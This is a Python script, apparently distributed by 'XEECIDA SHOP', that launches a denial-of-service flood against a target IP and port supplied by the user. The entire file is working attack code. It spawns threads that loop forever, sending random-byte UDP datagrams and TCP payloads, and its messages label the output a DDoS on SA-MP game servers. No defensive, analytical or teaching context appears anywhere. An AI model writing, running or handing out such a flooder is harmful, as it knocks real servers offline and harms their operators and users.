
import random
import socket
import threading
import os
import sys
import time

os.system("cls")

print("""  CREDIT : XEECIDA SHOP  """)

ip = str(input("  Target IP : "))
port = int(input("  Target Port : "))
choice = "y"
times = int(input("  Time : "))
threads = int(input("  Threads : "))

def run():
	data = random._urandom(2400)
	i = random.choice(("[*]","[!]","[#]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ip),int(port))
			for x in range(times):
				s.sendto(data,addr)
			print(i +"Xeecida Attack DDos to Server SAMP IP : ",ip)
		except:
			print("[!] Attack DDos Error !!!")

def run2():
	data = random._urandom(1200)
	i = random.choice(("[*]","[!]","[#]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			s.connect((ip,port))
			s.send(data)
			for x in range(times):
				s.send(data)
			print(i +"Xeecida Attack DDos to Server SAMP IP : ",ip)
		except:
			s.close()
			print("[!] Attack DDos Error !!!")
            

def run3():
	data = random._urandom(600)
	i = random.choice(("[*]","[!]","[#]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			s.connect((ip,port))
			s.send(data)
			for x in range(times):
				s.send(data)
			print(i +"Xeecida Attack DDos to Server SAMP IP : ",ip)
		except:
			s.close()
			print("[!] Attack DDos Error !!!")
            
  
def run4():
	data = random._urandom(300)
	i = random.choice(("[*]","[!]","[#]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			s.connect((ip,port))
			s.send(data)
			for x in range(times):
				s.send(data)
			print(i +"Xeecida Attack DDos to Server SAMP IP : ",ip)
		except:
			s.close()
			print("[!] Attack DDos Error !!!")
											
            
for y in range(threads):
	if choice == 'y':
		th = threading.Thread(target = run)
		th.start()
		th = threading.Thread(target = run2)
		th.start()
		th = threading.Thread(target = run3)
		th.start()
else:
		th = threading.Thread(target = run4)
		th.start()